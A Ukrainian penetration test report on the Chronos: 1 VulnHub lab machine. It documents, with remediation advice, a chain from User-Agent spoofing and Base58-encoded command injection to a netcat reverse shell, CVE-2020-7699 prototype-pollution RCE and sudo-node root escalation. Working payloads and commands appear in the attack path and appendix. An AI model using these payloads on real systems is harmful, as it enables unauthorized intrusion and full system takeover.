# Звіт про тестування на проникнення: Chronos: 1

29 грудня 2026 · @andriimikheyenko-afk

## Титульні дані та Executive Summary

| Поле | Значення |
| --- | --- |
| Об'єкт тестування | Віртуальна машина Chronos: 1 (VulnHub, запис 735), навчальний стенд |
| Замовник | SoftServe, курс "Cybersecurity Advanced" |
| Виконавець | andriimikheyenko |
| Тип тесту | Black box (відомий лише діапазон мережі) |
| Період тестування | грудень 2026 |
| Версія звіту | 1.0 |
| Гриф | Для навчального використання |

Загальний рівень ризику — **критичний**: неавторизований зловмисник із мережі отримує повний контроль (root) над сервером за кілька кроків, використовуючи вразливість прихованого вебсервісу, застарілу бібліотеку та надмірні sudo-права.

Мета тесту — перевірити, чи може зовнішній порушник отримати root-доступ до цільової машини. Мету досягнуто: отримано root-доступ і прочитано root-прапор. Виявлено вісім знахідок: одну критичну, дві високі, чотири середні та одну низьку.

| Критичність | Кількість |
| --- | --- |
| Критична | 1 |
| Висока | 2 |
| Середня | 4 |
| Низька | 1 |

Ключові рекомендації для керівництва:

1. Усунути виконання системних команд через вхідні дані сервісу `/date`.
2. Оновити вразливу бібліотеку `express-fileupload` і запускати сервіси від непривілейованих користувачів.
3. Прибрати sudo-права без пароля на `node` та `npm`.

## Область тестування та обмеження

Тестування обмежено однією віртуальною машиною в ізольованій лабораторній мережі.

| Параметр | Значення |
| --- | --- |
| Мережа, що сканувалась | 192.168.9.0/24 |
| Цільовий хост | 192.168.9.85 |
| Атакуюча машина | Kali Linux (192.168.9.97, у тій самій підмережі) |
| Платформа | Oracle VirtualBox |
| ОС цілі | Ubuntu 18.04 (OpenSSH 7.6p1, Apache 2.4.29) |
| Дозволені дії | Сканування, аналіз вебдодатку, експлуатація вразливостей, локальне підвищення привілеїв |
| Заборонені дії | Атаки на відмову в обслуговуванні, дії поза лабораторною мережею |
| Авторизація | Навчальне завдання; тестування проводиться виключно на власному стенді |

Обмеження: тест виконувався в одному сеансі, без перевірки стійкості до виявлення (немає SIEM/IDS), а результати стосуються лише стану образу на момент тестування. Доказом повної компрометації є отриманий root-шелл (`uid=0`).

## Методологія та інструменти

Тестування виконано за фазами стандарту PTES (Penetration Testing Execution Standard); оцінка критичності — за CVSS v3.1.

| Фаза PTES | Що виконано | Інструменти |
| --- | --- | --- |
| Збір інформації | Виявлення хоста та відкритих сервісів, визначення версій, аналіз вебсторінки | netdiscover, nmap, браузер |
| Аналіз вразливостей | Аналіз клієнтського JS, декодування Base58, перевірка версій залежностей | браузер (View Source), CyberChef |
| Експлуатація | Обхід User-Agent, Command Injection, reverse shell, Prototype Pollution RCE | curl, netcat, python3/requests |
| Post-exploitation | Перерахування сервісів, експлуатація express-fileupload, sudo-privesc до root | ss, ps, sudo, node |
| Звітність | Складання цього звіту | Markdown |

## Підсумок знахідок

Виявлено вісім знахідок, які разом утворюють ланцюг від анонімного мережевого доступу до root.

| ID | Назва | Критичність | CVSS v3.1 | Актив | Статус |
| --- | --- | --- | --- | --- | --- |
| F-01 | OS Command Injection у `/date` (неавтентифікований RCE) | Критична | 9.8 | 192.168.9.85:8000 (`/date`) | Відкрито |
| F-02 | Слабка «автентифікація» через заголовок User-Agent | Середня | 5.3 | 192.168.9.85:8000 | Відкрито |
| F-03 | Витік внутрішньої архітектури у клієнтському JavaScript | Середня | 5.3 | 192.168.9.85:80 | Відкрито |
| F-04 | Кодування (Base58) замість захисту параметрів | Низька | 3.7 | 192.168.9.85:8000 (`format`) | Відкрито |
| F-05 | Вразлива залежність express-fileupload 1.1.7-alpha.3 (CVE-2020-7699, Prototype Pollution RCE) | Висока | 8.1 | `chronos-v2` (127.0.0.1:8080) | Відкрито |
| F-06 | Надмірні sudo-права без пароля (`NOPASSWD` на `node`) → локальний root | Висока | 7.8 | sudoers користувача `imera` | Відкрито |
| F-07 | Відсутня валідація завантажуваних файлів (`parseNested`, довільні поля) | Середня | 5.3 | `chronos-v2` (127.0.0.1:8080) | Відкрито |
| F-08 | Мережеві сервіси від привілейованих облікових записів (порушення least privilege) | Середня | 5.0 | `chronos` / `chronos-v2` | Відкрито |

## Хронологія та шлях атаки

Корінь компрометації — OS Command Injection у прихованому API `/date`, захищеному лише заголовком User-Agent, у поєднанні з другим локальним сервісом на застарілій вразливій залежності та надмірними sudo-правами. Це дає неавтентифіковане виконання коду, а далі — повний ланцюг до root.

1. **Розвідка.** `netdiscover` виявив активні хости у `192.168.9.0/24`, серед них ціль `192.168.9.85`. `nmap -sC -sV -p- 192.168.9.85` показав три сервіси: **22/tcp** — OpenSSH **7.6p1 Ubuntu 4ubuntu0.3**, **80/tcp** — Apache httpd **2.4.29 (Ubuntu)**, **8000/tcp** — **Node.js Express framework**. MAC-адреса цілі `08:00:27:…` вказує на VirtualBox.

   ![netdiscover + nmap: ціль 192.168.9.85, порти 22/80/8000, OpenSSH 7.6p1, Apache 2.4.29, Node.js Express](screenshots/01-nmap-recon.png)

2. **Аналіз вебдодатку та виявлення прихованого API.** Сторінка `http://192.168.9.85/` — «Chronos — Date & Time». У **вихідному коді сторінки** (View Source) міститься JavaScript, який робить XHR-запит до прихованого сервісу на порту 8000: `http://chronos.local:8000/date?format=4ugYDuAkScCG5gMcZjEN3mALyG1dD5ZYsiCfWvQ2w9anYGyL` із заголовком `User-Agent: Chronos` (F-03).

   ![View Source сторінки Chronos: запит до chronos.local:8000/date?format=… з User-Agent: Chronos](screenshots/02-page-source.png)

3. **Декодування параметра `format`.** Рядок `4ugYDuAk…` — це **Base58** (не шифрування, F-04). Декодування (CyberChef «From Base58») дає формат команди `date`:
   ```
   '+Today is %A, %B %d, %Y %H:%M:%S.'
   ```
   Отже параметр `format` безпосередньо підставляється у системну команду `date` на сервері.

   ![CyberChef From Base58: 4ugYDuAk… → '+Today is %A, %B %d, %Y %H:%M:%S.'](screenshots/03-base58-decode.png)

4. **Обхід User-Agent та підтвердження Command Injection.** Прямий запит до `/date` без правильного заголовка повертає «Permission Denied» — єдиний контроль доступу це значення `User-Agent: Chronos` (F-02), яке тривіально підробляється. Додавши до декодованого формату команду shell (`;ls -la`) і закодувавши payload назад у Base58, отримано виконання довільної команди (F-01):
   ```
   # Обхід User-Agent (повертає дату):
   curl -s -H 'User-Agent: Chronos' \
     "http://192.168.9.85:8000/date?format=4ugYDuAkScCG5gMcZjEN3mALyG1dD5ZYsiCfWvQ2w9anYGyL"

   # Payload '+…';ls -la  →  Base58  →  виконання ls -la:
   curl -s -H 'User-Agent: Chronos' \
     "http://192.168.9.85:8000/date?format=ev6bGy99wjnctA21ATvLR8Xkptotq1Ssu3SZR3efG68AVURJRzjBHQoTn"
   ```
   У відповіді після дати повернувся вивід `ls -la` (файли `app.js`, `node_modules`, `package.json`) — **Command Injection підтверджено**.

   ![curl з User-Agent: Chronos: дата + вивід ls -la (app.js, node_modules, package.json)](screenshots/04-command-injection.png)

5. **Reverse shell (www-data).** Reverse-shell команду закодовано у Base58 і надіслано тим самим шляхом, із listener `nc -lvnp 8020` на Kali. Отримано інтерактивний shell: `id` → `uid=33(www-data)`, `pwd` → `/opt/chronos`.
   ```
   # payload: '+…';rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.168.9.97 8020 >/tmp/f  (→ Base58)
   curl -s -H 'User-Agent: Chronos' "http://192.168.9.85:8000/date?format=BuMiBZcp…"
   python3 -c 'import pty;pty.spawn("/bin/bash")'   # стабілізація TTY
   ```

   ![nc listener 8020: вхідне зʼєднання від 192.168.9.85, id=www-data, pwd=/opt/chronos](screenshots/05-reverse-shell-www-data.png)

6. **Виявлення другого сервісу та вразливої залежності.** У `/opt/` поруч із `chronos` знайдено каталог `chronos-v2`. `ss -tlnp` показав внутрішній сервіс на **`127.0.0.1:8080`**, недоступний ззовні. Його backend (`/opt/chronos-v2/backend/`) у `package.json` використовує **`express-fileupload` версії 1.1.7-alpha.3** (поряд з `ejs 3.1.5`, `express 4.17.1`). Ця альфа-версія містить **CVE-2020-7699** — Prototype Pollution, що веде до RCE (F-05). Файл `server.js` підтверджує вразливу конфігурацію: `app.use(fileupload({ parseNested: true }))` і рендеринг EJS (`res.render('index')`).

   ![/opt/chronos-v2/backend: ls -la (root), package.json з express-fileupload 1.1.7-alpha.3, ejs 3.1.5, express 4.17.1](screenshots/06-express-fileupload.png)

7. **Експлуатація CVE-2020-7699 (Prototype Pollution → RCE).** Через локальний сервіс на :8080 надіслано multipart-запит із полем `__proto__.outputFunctionName`, що забруднює прототип JavaScript-обʼєктів; наступний рендер EJS виконує впроваджений код (F-05, F-07). Для спрацювання вразливості запит мав містити **реальний файл** у multipart (поле-лише не тригерить middleware). Код виконано від імені користувача **imera** (uid=1000):
   ```
   python3 -c "import requests; requests.post('http://127.0.0.1:8080/', \
     files={'file': ('a.txt','AAAA'), '__proto__.outputFunctionName': \
     (None, 'x;process.mainModule.require(\"child_process\").exec(\"<reverse shell>\");x')}); \
     requests.get('http://127.0.0.1:8080/')"
   ```
   Другий listener `nc -lvnp 8021` отримав shell: `id` → `uid=1000(imera) … groups=…,27(sudo),…`. Користувач imera входить до групи **sudo**.

8. **Перерахування sudo та підвищення привілеїв до root.** `sudo -l` показав, що imera може без пароля запускати `node` і `npm` від root (F-06):
   ```
   User imera may run the following commands on chronos:
       (ALL) NOPASSWD: /usr/local/bin/npm *
       (ALL) NOPASSWD: /usr/local/bin/node *
   ```
   Оскільки `node` виконує довільний код, це миттєвий root:
   ```
   sudo /usr/local/bin/node -e 'require("child_process").spawn("/bin/bash",{stdio:[0,1,2]})'
   id   # uid=0(root) gid=0(root) groups=0(root)
   ```

9. **Фінал.** Прочитано root-прапор:
   ```
   cat /root/root.txt   →   YXBvcHNlIHNpb3BpIG1hemV1b3VtZSBvbmVpcmEK
   echo '…' | base64 -d →   apopse siopi mazeuoume oneira
   ```
   Мету досягнуто — отримано повний контроль над системою (`uid=0`). Доказом компрометації є root-шелл і прочитаний прапор.

   ![imera shell + sudo -l (NOPASSWD node/npm) + sudo node → root + cat /root/root.txt + декод Base64 → apopse siopi mazeuoume oneira](screenshots/07-privesc-root.png)

## Мапінг на MITRE ATT&CK

Відповідність реальних дій тактикам і технікам MITRE ATT&CK (Enterprise).

| Тактика | Техніка (ID) | Крок / команда |
| --- | --- | --- |
| Reconnaissance | Active Scanning (T1595) | `netdiscover -r 192.168.9.0/24` |
| Discovery | Network Service Discovery (T1046) | `nmap -sC -sV -p- 192.168.9.85` (22, 80, 8000) |
| Collection | Data from Information Repositories (T1213) | аналіз клієнтського JS → прихований API `:8000/date`, User-Agent |
| Defense Evasion | Deobfuscate/Decode Files or Information (T1140) | декодування Base58-параметра `format` |
| Defense Evasion | Impair Defenses: Disable or Modify Tools (T1562.001) | обхід контролю доступу підміною заголовка `User-Agent: Chronos` |
| Initial Access | Exploit Public-Facing Application (T1190) | Command Injection у `/date` → неавтентифікований RCE |
| Execution | Command and Scripting Interpreter: Unix Shell (T1059.004) | `;ls -la`, reverse shell через `nc` (www-data) |
| Execution | Command and Scripting Interpreter: Python (T1059.006) | python3/requests — експлойт CVE-2020-7699 |
| Discovery | System Network Connections Discovery (T1049) | `ss -tlnp` → внутрішній сервіс `127.0.0.1:8080` |
| Privilege Escalation | Exploitation for Privilege Escalation (T1068) | CVE-2020-7699 (Prototype Pollution) → RCE як `imera` |
| Privilege Escalation | Abuse Elevation Control Mechanism: Sudo and Sudo Caching (T1548.003) | `sudo -l`; `sudo node -e '…spawn("/bin/bash")'` → `uid=0` |
| Collection | Data from Local System (T1005) | `cat /root/root.txt` |

## Детальний опис знахідок

### F-01. OS Command Injection у `/date` (неавтентифікований RCE)

**Критичність:** Критична | **CVSS v3.1:** 9.8 (AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H) **Уражений актив:** 192.168.9.85:8000 (`/date`)

**Опис.** Сервіс Node.js/Express на порту 8000 приймає параметр `format` (закодований у Base58), декодує його й підставляє у системну команду `date` **без санітизації**. Метасимволи shell (`;`, `|`, `&&`, `$()`) дозволяють виконати довільні команди на сервері. Єдиний бар'єр — перевірка заголовка User-Agent (F-02), що тривіально обходиться.

**Вплив.** Неавтентифікований зовнішній зловмисник виконує довільний код і отримує reverse shell із правами `www-data` — повний контроль над застосунком і плацдарм для подальшого підвищення привілеїв.

**Кроки відтворення:**

1. Узяти декодований формат `'+Today is %A, %B %d, %Y %H:%M:%S.'`, додати `;<команда>`
2. Закодувати рядок у Base58
3. `curl -H 'User-Agent: Chronos' "http://192.168.9.85:8000/date?format=<base58>"`

**Докази:**

![curl з User-Agent: Chronos: дата + вивід ls -la](screenshots/04-command-injection.png)

![reverse shell www-data](screenshots/05-reverse-shell-www-data.png)

**Рекомендації:** не передавати вхідні дані в shell; форматувати дату засобами мови (наприклад, бібліотеками форматування без виклику `child_process`); якщо виклик системних утиліт неминучий — використовувати API без інтерпретації shell (`execFile` з масивом аргументів) і сувору білу валідацію формату.

**Посилання:** [CWE-78](https://cwe.mitre.org/data/definitions/78.html) (OS Command Injection), [OWASP Top 10 A03:2021](https://owasp.org/Top10/A03_2021-Injection/)

---

### F-02. Слабка «автентифікація» через заголовок User-Agent

**Критичність:** Середня | **CVSS v3.1:** 5.3 (AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N) **Уражений актив:** 192.168.9.85:8000

**Опис.** Доступ до API `/date` контролюється лише значенням заголовка `User-Agent: Chronos`. User-Agent — клієнтський заголовок, який будь-хто підробляє; це не механізм автентифікації й не забезпечує жодного контролю доступу.

**Вплив.** Зловмисник обходить «захист» одним заголовком і дістається до вразливого ендпойнта (F-01) без жодних облікових даних.

**Кроки відтворення:**

1. Прямий запит до `/date` без заголовка → «Permission Denied»
2. Той самий запит із `-H 'User-Agent: Chronos'` → відповідь повертається

**Докази:**

![curl -H 'User-Agent: Chronos' повертає дату (обхід)](screenshots/04-command-injection.png)

**Рекомендації:** впровадити справжню автентифікацію/авторизацію (токени, сесії) для службових API; не покладатися на клієнтські заголовки як на контроль доступу; за потреби — обмежити сервіс мережевим рівнем.

**Посилання:** [CWE-287](https://cwe.mitre.org/data/definitions/287.html) (Improper Authentication), [CWE-290](https://cwe.mitre.org/data/definitions/290.html) (Authentication Bypass by Spoofing), [OWASP Top 10 A07:2021](https://owasp.org/Top10/A07_2021-Identification_and_Authentication_Failures/)

---

### F-03. Витік внутрішньої архітектури у клієнтському JavaScript

**Критичність:** Середня | **CVSS v3.1:** 5.3 (AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N) **Уражений актив:** 192.168.9.85:80

**Опис.** Клієнтський JavaScript на головній сторінці розкриває внутрішню архітектуру: адресу прихованого API (`chronos.local:8000/date`), формат параметра (Base58) і необхідний заголовок `User-Agent: Chronos`. Уся логіка «безпеки» розміщена на стороні клієнта, де доступна для аналізу будь-кому.

**Вплив.** Зловмисник миттєво дізнається про додаткову точку входу (порт 8000) і правила звернення до неї, що напряму веде до експлуатації F-01/F-02.

**Кроки відтворення:**

1. Відкрити `http://192.168.9.85/`
2. View Source → прочитати URL, формат і заголовок у JS

**Докази:**

![View Source: запит до chronos.local:8000/date з User-Agent: Chronos](screenshots/02-page-source.png)

**Рекомендації:** не розкривати внутрішні ендпойнти та «секретні» заголовки в клієнтському коді; переносити логіку доступу на сервер; трактувати будь-що, що потрапляє до браузера, як публічне.

**Посилання:** [CWE-200](https://cwe.mitre.org/data/definitions/200.html) (Exposure of Sensitive Information), [OWASP Top 10 A05:2021](https://owasp.org/Top10/A05_2021-Security_Misconfiguration/)

---

### F-04. Кодування (Base58) замість захисту параметрів

**Критичність:** Низька | **CVSS v3.1:** 3.7 (AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:N/A:N) **Уражений актив:** 192.168.9.85:8000 (`format`)

**Опис.** Параметр `format` кодується у Base58, що створює ілюзію захисту. Base58 — це кодування (як Base64), а не шифрування: будь-хто декодує й повторно кодує значення без ключа.

**Вплив.** «Security by obscurity» не заважає зловмиснику зрозуміти формат і сконструювати власний payload (F-01); навпаки, приспане відчуття захисту знижує увагу до валідації вводу.

**Кроки відтворення:**

1. Декодувати значення `format` у CyberChef «From Base58» → читабельний формат `date`
2. Сформувати та закодувати власний payload

**Докази:**

![CyberChef From Base58 → '+Today is %A, %B %d, %Y %H:%M:%S.'](screenshots/03-base58-decode.png)

**Рекомендації:** не плутати кодування із захистом; покладатися на серверну валідацію вводу, а не на обфускацію параметрів.

**Посилання:** [CWE-649](https://cwe.mitre.org/data/definitions/649.html) (Reliance on Obfuscation without Integrity Checking), [OWASP Top 10 A02:2021](https://owasp.org/Top10/A02_2021-Cryptographic_Failures/)

---

### F-05. Вразлива залежність express-fileupload 1.1.7-alpha.3 (CVE-2020-7699, Prototype Pollution RCE)

**Критичність:** Висока | **CVSS v3.1:** 8.1 (AV:L/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H) **Уражений актив:** `chronos-v2` (127.0.0.1:8080)

**Опис.** Внутрішній сервіс `chronos-v2` використовує альфа-версію бібліотеки `express-fileupload` (1.1.7-alpha.3) з увімкненим `parseNested`. Ця версія вразлива до **CVE-2020-7699**: завантаження поля з іменем `__proto__.<prop>` забруднює прототип JavaScript-обʼєктів (Prototype Pollution). У поєднанні з рендерингом EJS (`outputFunctionName`) це дає **Remote Code Execution**.

**Вплив.** Зловмисник із локальним доступом (здобутим у F-01) виконує довільний код через сервіс :8080 і переходить до облікового запису `imera`, під яким працює сервіс.

**Кроки відтворення:**

1. Переглянути `/opt/chronos-v2/backend/package.json` → `express-fileupload: 1.1.7-alpha.3`
2. POST на `http://127.0.0.1:8080/` із **реальним файлом** і полем `__proto__.outputFunctionName`, що впроваджує код у `outputFunctionName`
3. GET на `/` → рендер EJS виконує впроваджений код (RCE як `imera`)

**Докази:**

![package.json: express-fileupload 1.1.7-alpha.3, ejs 3.1.5](screenshots/06-express-fileupload.png)

![RCE як imera + подальший privesc](screenshots/07-privesc-root.png)

**Рекомендації:** оновити `express-fileupload` до версії без CVE-2020-7699; вимкнути `parseNested`, якщо не потрібен; оновити `ejs`; впровадити відстеження вразливостей залежностей (SCA) і регулярні оновлення.

**Посилання:** [CVE-2020-7699](https://nvd.nist.gov/vuln/detail/CVE-2020-7699), [CWE-1321](https://cwe.mitre.org/data/definitions/1321.html) (Prototype Pollution), [CWE-1104](https://cwe.mitre.org/data/definitions/1104.html) (Use of Unmaintained Third Party Components), [OWASP Top 10 A06:2021](https://owasp.org/Top10/A06_2021-Vulnerable_and_Outdated_Components/)

---

### F-06. Надмірні sudo-права без пароля (`NOPASSWD` на `node`) → локальний root

**Критичність:** Висока | **CVSS v3.1:** 7.8 (AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H) **Уражений актив:** sudoers користувача `imera`

**Опис.** Користувачу `imera` у sudoers надано право запускати `/usr/local/bin/node` і `/usr/local/bin/npm` від root **без пароля** (`NOPASSWD`). Оскільки `node` виконує довільний JavaScript (а отже й системні команди), це еквівалентно повним root-правам.

**Вплив.** Будь-яке виконання коду від імені `imera` (здобуте у F-05) миттєво перетворюється на root через `sudo node -e '…'`, без жодного пароля.

**Кроки відтворення:**

1. `sudo -l` → `(ALL) NOPASSWD: /usr/local/bin/node *`
2. `sudo /usr/local/bin/node -e 'require("child_process").spawn("/bin/bash",{stdio:[0,1,2]})'`
3. `id` → `uid=0(root)`

**Докази:**

![sudo -l (NOPASSWD node/npm) + sudo node → uid=0(root) + root.txt](screenshots/07-privesc-root.png)

**Рекомендації:** прибрати право на запуск інтерпретаторів (`node`, `npm`) через sudo; дотримуватися принципу найменших привілеїв у sudoers; якщо певна дія потрібна — обмежити її конкретним скриптом із суворо контрольованими аргументами, а не довільним виконанням коду.

**Посилання:** [CWE-250](https://cwe.mitre.org/data/definitions/250.html) (Execution with Unnecessary Privileges), [CWE-269](https://cwe.mitre.org/data/definitions/269.html) (Improper Privilege Management), [OWASP Top 10 A04:2021](https://owasp.org/Top10/A04_2021-Insecure_Design/), [GTFOBins: node](https://gtfobins.github.io/gtfobins/node/#sudo)

---

### F-07. Відсутня валідація завантажуваних файлів (`parseNested`, довільні поля)

**Критичність:** Середня | **CVSS v3.1:** 5.3 (AV:L/AC:L/PR:L/UI:N/S:U/C:L/I:L/A:L) **Уражений актив:** `chronos-v2` (127.0.0.1:8080)

**Опис.** Сервіс `chronos-v2` приймає довільні multipart-поля без валідації їхніх імен, а `parseNested: true` вмикає рекурсивну обробку вкладених ключів. Це і є передумова для забруднення прототипу через поле `__proto__.*` (F-05).

**Вплив.** Відсутність валідації дозволяє надсилати небезпечні імена полів (`__proto__.*`) і таким чином впливати на поведінку всього застосунку (підсилює F-05); потенційно — DoS великими файлами й інші атаки на завантаження.

**Кроки відтворення:**

1. Надіслати multipart-запит із полем `__proto__.<prop>` → значення приймається та обробляється

**Докази:**

Фрагмент виводу `cat /opt/chronos-v2/backend/server.js`:

```js
app.use(fileupload({ parseNested: true }));
```

![package.json сервісу chronos-v2: вразлива версія express-fileupload 1.1.7-alpha.3](screenshots/06-express-fileupload.png)

![Запит із полем __proto__.outputFunctionName прийнято й оброблено: команда id виконалась як imera](screenshots/07-privesc-root.png)

**Рекомендації:** валідувати імена, типи й розмір полів/файлів за білим списком; вимкнути `parseNested`; відхиляти поля з іменами, що містять `__proto__`, `constructor`, `prototype`.

**Посилання:** [CWE-20](https://cwe.mitre.org/data/definitions/20.html) (Improper Input Validation), [CWE-1321](https://cwe.mitre.org/data/definitions/1321.html) (Prototype Pollution), [OWASP Top 10 A03:2021](https://owasp.org/Top10/A03_2021-Injection/)

---

### F-08. Мережеві сервіси від привілейованих облікових записів (порушення least privilege)

**Критичність:** Середня | **CVSS v3.1:** 5.0 (AV:L/AC:L/PR:L/UI:N/S:U/C:L/I:L/A:L) **Уражений актив:** `chronos` / `chronos-v2`

**Опис.** Сервіс `chronos-v2` працює під обліковим записом `imera`, який входить до групи `sudo` і має небезпечні sudo-права (F-06). Компрометація мережевого сервісу через його ж вразливість (F-05) одразу дає доступ до привілейованого користувача, звідки до root — один крок.

**Вплив.** Порушення принципу найменших привілеїв робить ланцюг до root коротшим: RCE у сервісі = обліковий запис у групі sudo = фактично root.

**Кроки відтворення:**

1. Після RCE у `chronos-v2` (F-05): `id` → `uid=1000(imera) … groups=…,27(sudo)`

**Докази:**

![id imera (у групі sudo) → sudo node → root](screenshots/07-privesc-root.png)

**Рекомендації:** запускати мережеві сервіси під виділеними непривілейованими обліковими записами, що не входять до `sudo` і не мають sudo-прав; ізолювати сервіси (окремі користувачі, systemd-пісочниці, контейнери).

**Посилання:** [CWE-250](https://cwe.mitre.org/data/definitions/250.html) (Execution with Unnecessary Privileges), [CWE-269](https://cwe.mitre.org/data/definitions/269.html) (Improper Privilege Management), [OWASP Top 10 A04:2021](https://owasp.org/Top10/A04_2021-Insecure_Design/)

---

## Рекомендації та план усунення

| № | Знахідка | Рекомендація | Пріоритет | Термін |
| --- | --- | --- | --- | --- |
| 1 | F-01 | Усунути Command Injection: форматувати дату без виклику shell, сувора валідація вводу | Критичний | Негайно |
| 2 | F-06 | Прибрати `NOPASSWD` на `node`/`npm` у sudoers | Критичний | Негайно |
| 3 | F-05 | Оновити `express-fileupload` (усунути CVE-2020-7699), вимкнути `parseNested` | Високий | 7 днів |
| 4 | F-08 | Перевести сервіси на непривілейовані облікові записи поза групою sudo | Високий | 7 днів |
| 5 | F-02 | Справжня автентифікація службових API замість перевірки User-Agent | Середній | 14 днів |
| 6 | F-07 | Валідація завантажень за білим списком, фільтрація небезпечних імен полів | Середній | 14 днів |
| 7 | F-03 | Прибрати внутрішні ендпойнти/заголовки з клієнтського коду | Середній | 14 днів |
| 8 | F-04 | Не покладатися на кодування як на захист; серверна валідація | Низький | 30 днів |

Порядок визначено за комбінацією критичності й простоти усунення: пункти 1–2 розривають найкоротший шлях (неавтентифікований RCE і миттєвий sudo-root), далі усуваються ланки, що живлять ланцюг атаки.

## Висновки та критерії ретесту

Ціль тестування досягнута повністю: отримано root-доступ (`uid=0`) і root-прапор `apopse siopi mazeuoume oneira`. Причиною стала не одна вразливість, а ланцюг слабких місць — витік прихованого API у клієнтському коді, примітивний контроль доступу за User-Agent, OS Command Injection у `/date`, застаріла вразлива залежність `express-fileupload` (Prototype Pollution RCE) і надмірні sudo-права без пароля на `node`. Усунення лише однієї ланки знизило б ризик, але не усунуло б шлях до root повністю.

Ретест вважається успішним, якщо:

- ендпойнт `/date` не передає вхідні дані в shell і виконує сувору валідацію формату;
- службові API захищені справжньою автентифікацією, а не заголовком User-Agent;
- `express-fileupload` оновлено до версії без CVE-2020-7699, `parseNested` вимкнено;
- мережеві сервіси працюють під непривілейованими обліковими записами поза групою sudo;
- з sudoers прибрано `NOPASSWD` на інтерпретатори (`node`, `npm`);
- внутрішні ендпойнти й заголовки не розкриваються у клієнтському коді.

Рекомендований термін повторної перевірки — після виконання пунктів 1–4 плану усунення, орієнтовно протягом 14 днів з моменту подання цього звіту.

## Додатки

### A. Використані команди

```sh
sudo netdiscover -r 192.168.9.0/24
sudo nmap -sC -sV -p- 192.168.9.85
curl -s -H 'User-Agent: Chronos' \
  "http://192.168.9.85:8000/date?format=4ugYDuAkScCG5gMcZjEN3mALyG1dD5ZYsiCfWvQ2w9anYGyL"
curl -s -H 'User-Agent: Chronos' \
  "http://192.168.9.85:8000/date?format=ev6bGy99wjnctA21ATvLR8Xkptotq1Ssu3SZR3efG68AVURJRzjBHQoTn"
nc -lvnp 8020
python3 -c 'import pty;pty.spawn("/bin/bash")'
ls -la /opt/
cat /opt/chronos-v2/backend/package.json
cat /opt/chronos-v2/backend/server.js
ss -tlnp
nc -lvnp 8021
python3 -c "import requests; requests.post('http://127.0.0.1:8080/', \
  files={'file': ('a.txt','AAAA'), '__proto__.outputFunctionName': \
  (None, 'x;process.mainModule.require(\"child_process\").exec(\"<reverse shell>\");x')}); \
  requests.get('http://127.0.0.1:8080/')"
sudo -l
sudo /usr/local/bin/node -e 'require("child_process").spawn("/bin/bash",{stdio:[0,1,2]})'
id
cat /root/root.txt | base64 -d
```

### B. Перелік інструментів

| Інструмент | Призначення |
| --- | --- |
| netdiscover | Виявлення живих хостів у мережі через ARP |
| nmap | Сканування портів і визначення сервісів |
| браузер (View Source) | Аналіз клієнтського JS, виявлення прихованого API |
| CyberChef | Декодування/кодування Base58 |
| curl | Обхід User-Agent, Command Injection |
| netcat (nc) | Reverse shell listener |
| python3 / requests | Експлойт CVE-2020-7699 (Prototype Pollution) |
| ss / ps | Перерахування внутрішніх сервісів |
| sudo / node | Підвищення привілеїв до root |

### C. Шкала оцінювання критичності (CVSS v3.1)

| Діапазон CVSS | Критичність |
| --- | --- |
| 9.0 – 10.0 | Критична |
| 7.0 – 8.9 | Висока |
| 4.0 – 6.9 | Середня |
| 0.1 – 3.9 | Низька |

### D. Зібрані облікові дані та доступи

| Обліковий запис | Спосіб отримання |
| --- | --- |
| www-data | OS Command Injection у `/date` (F-01) → reverse shell |
| imera (uid=1000, група sudo) | CVE-2020-7699 (Prototype Pollution RCE) у `chronos-v2` (F-05) |
| root (uid=0) | `sudo node` без пароля (F-06) |

### E. Результат

| Ціль | Розташування | Спосіб отримання |
| --- | --- | --- |
| Доступ www-data | `/opt/chronos` | Command Injection у `/date` (Base58 payload) |
| Доступ imera | `chronos-v2` :8080 | Prototype Pollution (CVE-2020-7699) |
| Root (`uid=0`) | `sudo /usr/local/bin/node` | NOPASSWD sudo на `node` |
| Root-прапор | `/root/root.txt` | `apopse siopi mazeuoume oneira` (з Base64) |
